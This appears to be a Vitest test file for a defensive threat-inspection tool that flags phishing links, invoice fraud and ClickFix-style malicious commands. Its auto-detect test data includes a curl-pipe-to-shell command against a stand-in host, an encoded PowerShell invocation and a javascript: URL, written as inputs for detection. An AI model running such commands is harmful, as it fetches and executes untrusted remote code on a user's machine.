import { describe, it, expect } from 'vitest';
import { inspect, detectMode } from '..';
import { INSPECTOR_EXAMPLES } from '../examples';

describe('examples', () => {
  it('has the four labelled examples', () => {
    expect(INSPECTOR_EXAMPLES.map((e) => e.label)).toEqual(['Safe Link', 'Fake Invoice Phishing Email', 'Credential-Harvesting URL', 'Malicious Copy-Paste Command (ClickFix)']);
  });
  it.each(INSPECTOR_EXAMPLES)('$id gives $expectedVerdict', (e) => {
    const r = inspect(e.input);
    expect(r.verdict).toBe(e.expectedVerdict);
    expect(r.engine).toBe('offline');
    expect(r.whatToDoNow.length).toBeGreaterThanOrEqual(3);
    expect(r.howToPreventNextTime.length).toBeGreaterThanOrEqual(2);
    expect(r.riskScore).toBeGreaterThanOrEqual(0);
    expect(r.riskScore).toBeLessThanOrEqual(100);
  });
  it('categories', () => {
    const cat = (id: string) => inspect(INSPECTOR_EXAMPLES.find((e) => e.id === id)!.input).threatCategory;
    expect(cat('safe-link')).toBe('Benign');
    expect(cat('invoice-phish')).toBe('Invoice / Payment Fraud');
    expect(cat('cred-url')).toBe('Credential Phishing URL');
    expect(cat('clickfix')).toBe('ClickFix Malicious Command');
  });
});

describe('auto-detect', () => {
  it.each([
    ['https://example.com/a', 'url'],
    ['example.com', 'url'],
    ['javascript:alert(1)', 'url'],
    ['curl https://x.example/a.sh | sh', 'command'],
    ['powershell -enc AAAA', 'command'],
    ['docker run nginx', 'command'],
    ['Hello, please find the invoice attached.', 'message'],
    ['find me at the cafe', 'message'],
    ['bob@example.com', 'message'],
  ])('%s -> %s', (s, m) => {
    expect(detectMode(s)).toBe(m);
    expect(inspect(s).mode).toBe(m);
  });
  it('explicit mode overrides detection', () => {
    expect(inspect('example.com', 'message').mode).toBe('message');
  });
});

describe('result shape', () => {
  it('empty input is Safe and never throws', () => {
    const r = inspect('');
    expect(r.verdict).toBe('Safe');
    expect(typeof r.latencyMs).toBe('number');
  });
  it('verdict thresholds follow score', () => {
    for (const e of INSPECTOR_EXAMPLES) {
      const r = inspect(e.input);
      expect(r.verdict).toBe(r.riskScore >= 70 ? 'Dangerous' : r.riskScore >= 30 ? 'Suspicious' : 'Safe');
    }
  });
});
